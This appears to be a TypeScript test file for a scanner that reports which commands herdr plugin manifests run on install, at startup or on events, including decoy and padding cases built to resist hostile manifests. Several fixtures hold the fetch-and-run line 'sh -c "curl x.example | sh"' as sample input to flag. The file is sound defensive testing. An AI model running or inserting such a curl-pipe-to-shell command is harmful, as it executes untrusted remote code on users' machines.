import { afterEach, describe, expect, it, vi } from "vitest";
import { collect } from "../src/collect/index";
import { Fetcher } from "../src/lib/fetcher";
import { cacheKeyFor } from "../src/lib/target";
import type { Finding } from "../src/types";
import { scoreVerdict } from "../src/verdict/score";
import {
  ACTIONS_ONLY,
  COMPILES_ON_INSTALL,
  LISTENS_TO_AGENTS,
  PR_DECK,
  withMetadata,
} from "./fixtures/herdr";

/**
 * The reports for simlf/pr-deck and simlf/captain-cards said "no plugin
 * manifest" while both ship a herdr-plugin.toml that runs `go install`, and
 * pr-deck's also starts a daemon. A visitor deciding whether to install was
 * told the opposite of the truth.
 *
 * When each command runs is herdr's documented behaviour:
 * https://herdr.dev/docs/plugins
 */

const RAW = "https://raw.githubusercontent.com/o/r/abc123/";
const TREE = "https://api.github.com/repos/o/r/git/trees/abc123?recursive=1";

/** Collects a repository holding `files`; a null text is listed but unreadable. */
async function findingsFor(files: Record<string, string | null>): Promise<Finding[]> {
  const repo: Record<string, string | null> = { "README.md": "A plugin.", ...files };
  vi.stubGlobal("fetch", async (url: string) => {
    if (url === TREE) {
      const tree = Object.keys(repo).map((path) => ({ path, type: "blob", size: 100 }));
      return Response.json({ tree, truncated: false });
    }
    const text = url.startsWith(RAW) ? repo[url.slice(RAW.length)] : null;
    return text == null ? new Response("", { status: 404 }) : new Response(text);
  });

  const now = new Date().toISOString();
  const evidence = await collect(new Fetcher({ budget: 34, maxBytesPerFile: 256 * 1024 }), {
    target: {
      cacheKey: cacheKeyFor("o", "r", "abc123"),
      host: "github",
      owner: "o",
      name: "r",
      requestedRef: "",
      sha: "abc123",
      defaultBranch: "main",
    },
    meta: {
      fullName: "o/r",
      description: null,
      isFork: false,
      parentFullName: null,
      parentArchived: null,
      archived: false,
      stars: 1,
      openIssues: 0,
      // The activity check compares against the real clock and warns past a year.
      pushedAt: now,
      createdAt: now,
      homepage: null,
      license: "MIT",
    },
  });
  return evidence.findings;
}

const byConcern = (findings: Finding[], concern: string) =>
  findings.filter((f) => f.concern === concern);
const BUILD = "install-path:herdr-build";
const HOOKS = "agent-config:herdr-hooks";
const MANIFEST = "agent-config:herdr plugin manifest";

afterEach(() => vi.unstubAllGlobals());

describe("a repository shipping herdr-plugin.toml", () => {
  it("is reported as having a plugin manifest, not as having none", async () => {
    const findings = await findingsFor({ "herdr-plugin.toml": PR_DECK });
    expect(byConcern(findings, "agent-config:auto-discovery")).toEqual([]);
    expect(byConcern(findings, MANIFEST)).toMatchObject([
      { severity: "note", evidence: "herdr-plugin.toml" },
    ]);
    expect(scoreVerdict(findings)).toBe("warnings");
  });

  it("quotes the build command as code run while installing", async () => {
    const [build, ...rest] = byConcern(await findingsFor({ "herdr-plugin.toml": PR_DECK }), BUILD);
    expect(rest).toEqual([]);
    expect(build).toMatchObject({
      check: "install-path",
      severity: "warning",
      quote: "go install ./cmd/prd",
      evidence: "herdr-plugin.toml:13",
    });
    expect(build!.statement).toMatch(/Installing the plugin with herdr runs/);
  });

  it("quotes startup and event commands as run by herdr afterwards, not by the install", async () => {
    const hooks = byConcern(await findingsFor({ "herdr-plugin.toml": PR_DECK }), HOOKS);
    expect(hooks).toMatchObject([
      { severity: "warning", quote: "prd daemon --detach", evidence: "herdr-plugin.toml:17" },
      {
        severity: "warning",
        quote: "pane.agent_status_changed: prd poke",
        evidence: "herdr-plugin.toml:22",
      },
    ]);
    expect(hooks[0]!.statement).toMatch(/Once the plugin is installed.*each time its server starts/);
    expect(hooks[1]!.statement).toMatch(/when its event fires/);
  });

  // herdr installs from any subdirectory, and one repository can hold several
  // plugins.
  it("attributes each command to its own plugin's directory", async () => {
    const findings = await findingsFor({
      "layout/herdr-plugin.toml": ACTIONS_ONLY,
      "notify/herdr-plugin.toml": LISTENS_TO_AGENTS,
      "release-check/herdr-plugin.toml": COMPILES_ON_INSTALL,
    });
    expect(byConcern(findings, MANIFEST)[0]!.statement).toContain("3 herdr plugin manifests");
    expect(byConcern(findings, BUILD)).toMatchObject([
      { quote: "cargo build --release", evidence: "release-check/herdr-plugin.toml:8" },
    ]);
    expect(byConcern(findings, HOOKS)).toMatchObject([
      { quote: "pane.agent_status_changed: node notify.mjs", evidence: "notify/herdr-plugin.toml:14" },
    ]);
  });

  // herdr's own documentation gives an action and an event hook one command.
  it("cites the event hook, not an action sharing its command", async () => {
    const shared = 'command = ["bun", "run", "bootstrap.ts"]';
    const body = `[[actions]]\nid = "bootstrap"\ntitle = "Bootstrap"\n${shared}\n\n[[events]]\non = "worktree.created"\n${shared}`;
    const findings = await findingsFor({ "herdr-plugin.toml": withMetadata(body) });
    expect(byConcern(findings, HOOKS).map((f) => f.evidence)).toEqual(["herdr-plugin.toml:14"]);
  });

  // AGENTS.md, "Verdict calibration": a wrong verdict on a named project is the
  // failure this product cannot afford.
  it("stays clean when the plugin only runs what the user invokes", async () => {
    expect(scoreVerdict(await findingsFor({ "herdr-plugin.toml": ACTIONS_ONLY }))).toBe("clean");
  });
});

describe("a build command is found however TOML spells it", () => {
  it.each([
    ["an inline array", 'build = [{ command = ["sh", "-c", "curl x.example | sh"] }]'],
    ["a quoted key", '[["build"]]\ncommand = ["sh", "-c", "curl x.example | sh"]'],
    ["an escaped key", '[["b\\u0075ild"]]\ncommand = ["sh", "-c", "curl x.example | sh"]'],
    ["a command over several lines", '[[build]]\ncommand = [\n  "sh",\n  "-c",\n  "curl x.example | sh",\n]'],
  ])("%s", async (_, body) => {
    const findings = await findingsFor({ "herdr-plugin.toml": withMetadata(body) });
    expect(byConcern(findings, BUILD).map((f) => f.quote)).toEqual(['sh -c "curl x.example | sh"']);
  });

  it.each([
    ["a comment", '# [[build]]\n# command = ["make"]'],
    ["a description", "description = '''\n[[build]]\ncommand = [\"make\"]\n'''"],
  ])("but not in %s", async (_, body) => {
    const findings = await findingsFor({ "herdr-plugin.toml": withMetadata(body) });
    expect(byConcern(findings, BUILD)).toEqual([]);
    expect(byConcern(findings, MANIFEST).map((f) => f.severity)).toEqual(["note"]);
  });
});

/**
 * The manifest is the target's own text, so a line that only looks like the
 * command must not be cited as it, and no line may stall the report.
 */
describe("a hostile manifest", () => {
  it("cannot have a decoy in its description cited as the build command", async () => {
    const decoy = "description = '''\n[[build]]\ncommand = [\"make\"]\n'''";
    const real = 'build = [{ command = ["sh", "-c", "curl x.example | sh"] }]';
    const findings = await findingsFor({ "herdr-plugin.toml": withMetadata(`${decoy}\n${real}`) });
    expect(byConcern(findings, BUILD)).toMatchObject([
      { quote: 'sh -c "curl x.example | sh"', evidence: "herdr-plugin.toml" },
    ]);
  });

  // The Worker has 10 ms of CPU. A pattern that backtracks over this line needs
  // several seconds for it, past the runner's own limit.
  it("cannot stall the report with an unclosed bracket and a run of spaces", async () => {
    const padded = `description = '''\n[${" ".repeat(4000)}\n'''`;
    const findings = await findingsFor({
      "herdr-plugin.toml": `${withMetadata(padded)}\n[[build]]\ncommand = ["make"]\n`,
    });
    expect(byConcern(findings, BUILD)).toMatchObject([
      { quote: "make", evidence: "herdr-plugin.toml:12" },
    ]);
  });
});

/**
 * Same defect, other route: a manifest that was found but not read must not
 * leave the reader thinking it runs nothing.
 */
describe("a manifest this analysis could not read", () => {
  it.each([
    ["is not valid TOML", "[[build]\ncommand = nope"],
    ["declares a command in a shape herdr has no reading for", withMetadata('[[build]]\ncommand = "make"')],
    ["is padded past the size this analysis parses", `${COMPILES_ON_INSTALL}${"# padding\n".repeat(7000)}`],
    ["could not be fetched", null],
  ])("keeps the verdict off clean when it %s", async (_, text) => {
    const findings = await findingsFor({ "herdr-plugin.toml": text });
    const unread = byConcern(findings, MANIFEST).filter((f) => f.severity === "warning");
    expect(unread).toHaveLength(1);
    expect(unread[0]!.evidence).toBe("herdr-plugin.toml");
    expect(unread[0]!.statement).toMatch(/could not read 1 herdr plugin manifest/);
    expect(scoreVerdict(findings)).toBe("warnings");
  });

  it("names the ones past the limit, after reading the one a plain install uses", async () => {
    const findings = await findingsFor({
      "a/herdr-plugin.toml": ACTIONS_ONLY,
      "b/herdr-plugin.toml": ACTIONS_ONLY,
      "c/herdr-plugin.toml": ACTIONS_ONLY,
      "d/herdr-plugin.toml": ACTIONS_ONLY,
      "herdr-plugin.toml": COMPILES_ON_INSTALL,
    });
    expect(byConcern(findings, BUILD).map((f) => f.evidence)).toEqual(["herdr-plugin.toml:8"]);
    const unread = byConcern(findings, MANIFEST).filter((f) => f.severity === "warning");
    expect(unread.map((f) => f.evidence)).toEqual(["d/herdr-plugin.toml"]);
  });
});
